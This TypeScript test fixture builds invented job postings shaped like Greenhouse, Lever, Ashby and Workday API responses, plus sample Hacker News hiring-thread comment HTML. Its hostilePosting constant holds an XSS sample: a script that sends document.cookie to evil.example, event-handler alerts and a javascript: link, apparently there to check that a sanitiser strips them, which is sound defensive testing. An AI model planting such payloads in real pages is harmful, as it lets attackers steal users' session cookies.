/**
 * Invented job boards in the shape of each provider's public API. The
 * companies, the postings and the people are made up. A test changes them
 * to prove what a pull does with each case.
 */

/** One invented posting, before it takes the shape of a provider. */
export type FakePosting = {
  readonly id: string;
  readonly title: string;
  readonly place: string;
  readonly html: string;
  readonly remote?: boolean;
};

/** The JSON of `GET boards-api.greenhouse.io/v1/boards/<name>/jobs?content=true`. */
export function greenhouseJson(name: string, postings: ReadonlyArray<FakePosting>) {
  return {
    jobs: postings.map((posting) => ({
      id: Number(posting.id),
      internal_job_id: Number(posting.id) + 1,
      title: posting.title,
      updated_at: '2026-11-20T09:00:00-05:00',
      first_published: '2026-11-18T08:30:00-05:00',
      application_deadline: '2027-01-05T02:45:00-05:00',
      requisition_id: null,
      location: { name: posting.place },
      absolute_url: `https://job-boards.greenhouse.io/${name}/jobs/${posting.id}`,
      language: 'en',
      metadata: null,
      // Greenhouse writes the HTML of a posting as entities.
      content: posting.html
        .replaceAll('&', '&amp;')
        .replaceAll('<', '&lt;')
        .replaceAll('>', '&gt;'),
      departments: [{ id: 7, name: 'Engineering', parent_id: null, child_ids: [] }],
      offices: [],
      pay_input_ranges: [
        { min_cents: 12_000_000, max_cents: 15_000_000, currency_type: 'USD', title: 'US' },
      ],
    })),
    meta: { total: postings.length },
  };
}

/** The JSON of `GET api.lever.co/v0/postings/<name>?mode=json`. */
export function leverJson(name: string, postings: ReadonlyArray<FakePosting>) {
  return postings.map((posting) => ({
    id: posting.id,
    text: posting.title,
    categories: { location: posting.place, commitment: 'Full-time', team: 'Engineering' },
    workplaceType: posting.remote ? 'remote' : 'on-site',
    hostedUrl: `https://jobs.lever.co/${name}/${posting.id}`,
    applyUrl: `https://jobs.lever.co/${name}/${posting.id}/apply`,
    description: posting.html,
    descriptionPlain: posting.html.replaceAll(/<[^>]+>/gu, ''),
    lists: [
      { text: 'What you will do', content: '<li>Keep the queue quiet</li><li>Write it down</li>' },
    ],
    additional: '',
    additionalPlain: 'We answer every application.',
    createdAt: 1_763_600_000_000,
    salaryRange: { currency: 'EUR', interval: 'per-year-salary', min: 70_000, max: 90_000 },
  }));
}

/** The JSON of `GET api.ashbyhq.com/posting-api/job-board/<name>`. */
export function ashbyJson(name: string, postings: ReadonlyArray<FakePosting>) {
  return {
    apiVersion: '1',
    jobs: postings.map((posting) => ({
      id: posting.id,
      title: posting.title,
      location: posting.place,
      secondaryLocations: [],
      department: 'Engineering',
      team: 'Platform',
      isListed: true,
      isRemote: posting.remote ?? false,
      workplaceType: posting.remote ? 'Remote' : 'OnSite',
      descriptionHtml: posting.html,
      descriptionPlain: posting.html.replaceAll(/<[^>]+>/gu, ''),
      publishedAt: '2026-11-19T10:00:00.000+00:00',
      employmentType: 'FullTime',
      compensation: {
        compensationTierSummary: '€80K – €100K',
        scrapeableCompensationSalarySummary: '€80K - €100K',
      },
      jobUrl: `https://jobs.ashbyhq.com/${name}/${posting.id}`,
      applyUrl: `https://jobs.ashbyhq.com/${name}/${posting.id}/application`,
    })),
  };
}

export const workdayBoardUrl = 'https://brambleway.wd12.myworkdayjobs.com/ExternalCareers';

export const workdayPath = (id: string) => `/job/Oslo/Role_R${id}`;

/** One page of the Workday CXS list, with only the fields visible in a listing. */
export function workdayPage(postings: ReadonlyArray<FakePosting>, total = postings.length) {
  return {
    total,
    jobPostings: postings.map((posting) => ({
      externalPath: workdayPath(posting.id),
      title: posting.title,
      locationsText: posting.place,
      postedOn: 'Posted Today',
    })),
  };
}

/** A Workday CXS detail response. */
export function workdayDetail(posting: FakePosting) {
  return {
    jobPostingInfo: {
      title: posting.title,
      location: posting.place,
      jobDescription: posting.html,
      jobReqId: `R${posting.id}`,
      externalUrl: workdayBoardUrl + workdayPath(posting.id),
      startDate: '2026-11-20',
      timeType: 'Full time',
      remoteType: posting.remote ? 'Remote' : 'On-site',
    },
  };
}

/** A posting with a script, an event handler and a link that must never run or render. */
export const hostilePosting =
  '<p onmouseover="alert(1)">Build the <b>ledger</b> service.</p>' +
  '<script>fetch("https://evil.example/" + document.cookie)</script>' +
  '<img src=x onerror="alert(2)"><ul><li>Rust &amp; Go</li><li>On call 1 week in 6</li></ul>' +
  '<style>body{display:none}</style><a href="javascript:alert(3)">Apply</a>';

/**
 * Top-level comments of a "Who is hiring?" thread, in the HTML that the
 * Algolia Hacker News API sends: entities for `'`, `/` and `&`, `<p>` before
 * each next paragraph, and links as `<a href>`. The companies and people are
 * made up; the shapes follow real posts.
 */
export const hnCommentHtml = {
  piped:
    'Quillfeather | Senior Frontend Engineer | Oslo, Norway | HYBRID | Full-time | NOK 900k–1.1M<p>We build ledgers for fjord ferries. You&#x27;ll own the booking UI.<p>Apply: <a href="https:&#x2F;&#x2F;jobs.ashbyhq.com&#x2F;quillfeather&#x2F;5f1c2d3e" rel="nofollow">https:&#x2F;&#x2F;jobs.ashbyhq.com&#x2F;quillfeather&#x2F;5f1c2d3e</a>',
  severalTitles:
    'Ottermile (YC W24) | Staff Engineer, Senior Frontend Engineer | REMOTE (US &amp; EU) | $180k - $230k + equity<p>Ottermile maps rivers for insurers.<p>Email jobs@ottermile.example with &quot;HN&quot; in the subject.',
  placeAndRemote:
    'Fernwick Labs | Frontend Developer | Berlin, Germany &#x2F; REMOTE | Full-time | €70k to €90k<p>We make maps of quiet places. <a href="https:&#x2F;&#x2F;fernwick.example&#x2F;careers" rel="nofollow">https:&#x2F;&#x2F;fernwick.example&#x2F;careers</a>',
  onsite:
    'Brambleway | Backend Engineer | San Francisco | ONSITE | Full-time | $160k–$200k<p>Payments for bakeries. Go and Postgres.',
  seeking:
    'SEEKING WORK - Lisbon - Remote<p>Senior frontend engineer, 8 years of React. Email: someone@example.com',
  noFields:
    'We are hiring a senior frontend engineer to join our tiny team in Oslo!<p>Write to us.',
  stackAndRupees:
    'Larchwood | Senior Backend Engineer | Node.js, React Native, AWS | ₹30–40 LPA | Pune, India<p>Payments for co-ops.',
  linkInLine:
    'Mossgate | Senior Frontend Engineer | Remote | mossgate.example&#x2F;jobs<p>We build tools for libraries.',
} as const;
